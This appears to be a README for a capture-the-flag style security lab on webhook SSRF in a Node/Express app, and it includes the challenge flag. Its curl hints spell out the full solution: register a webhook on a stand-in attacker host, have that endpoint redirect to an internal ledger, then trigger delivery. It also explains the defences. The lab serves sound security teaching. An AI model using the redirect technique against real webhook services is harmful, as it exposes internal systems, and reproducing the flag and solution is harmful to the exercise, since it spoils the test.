# Webhook SSRF (TOCTOU) — Hard

**Category:** 04-ssrf
**Stack:** Node.js / Express
**Difficulty:** Hard — re-validation is genuinely correct; a second, unrelated bug remains

## One-time setup

Same as the medium tier — add this to `/etc/hosts` (one time, if you
haven't already):

```
127.0.0.1 attacker-server.example.com
```

## Real-World Context

This is the real lesson of the whole category, distilled: fixing one
bug doesn't fix an adjacent bug that happens to combine with it. The
TOCTOU re-validation here is implemented completely correctly — if
you'd tried to literally re-register an internal URL, or if the
registered host had somehow become internal between calls, this fix
would catch it. It just doesn't do anything about what the registered
host's *own server* chooses to respond with at delivery time, because
redirect-following was never part of what this fix was validating.

## Objective

EventHook now re-validates the registered webhook's hostname
immediately before every delivery — not just at registration. Reach
the internal ledger anyway.

Flag: `FLAG{webhook_ssrf_toctou_redirect_hard_ok}`

## How to Run

```bash
chmod +x run.sh
./run.sh   # port 12603
```

Visit: `http://localhost:12603`

## Tools to Use

- **Burp Suite** (Repeater) — same sequence as the medium tier; notice
  the re-validation doesn't change the outcome at all
- **curl** — drive the sequence directly

## Hints

1. The medium-tier technique still applies here almost unchanged —
   try it exactly as before.
2. Think about exactly what the re-validation check re-checks:
   `webhookUrl`'s hostname. Does a redirect change what `webhookUrl`
   itself is?

## Curl Hints

```bash
curl -s -X POST http://localhost:12603/register-webhook \
  --data-urlencode "url=http://attacker-server.example.com:12603/my-endpoint"

curl -s -X POST http://localhost:12603/configure-my-endpoint \
  --data-urlencode "redirectTo=http://localhost:19603/orders/internal-ledger"

curl -s -X POST http://localhost:12603/trigger-event
```

## What's Actually Happening (read after solving)

```js
if (isInternalHost(parsed.hostname)) { ... }   // ✅ re-checked, genuinely, every delivery
const r = await fetch(webhookUrl);              // 🚨 ...but this still follows redirects
```

`webhookUrl` never changes — it's still
`http://attacker-server.example.com:12603/my-endpoint`, which is
genuinely, honestly not internal, every single time it's re-checked.
The redirect that endpoint issues is a completely separate piece of
information the validation function was never asked about. Properly
fixing this requires either disabling redirect-following entirely and
re-validating each hop's destination manually (the same fix Lab 2's
hard tier needed), or — the more durable answer, repeated throughout
this entire category — moving SSRF defense to the network layer, where
no amount of application-level cleverness about what to check and when
can be quietly outflanked by a bug nobody thought to connect to it.
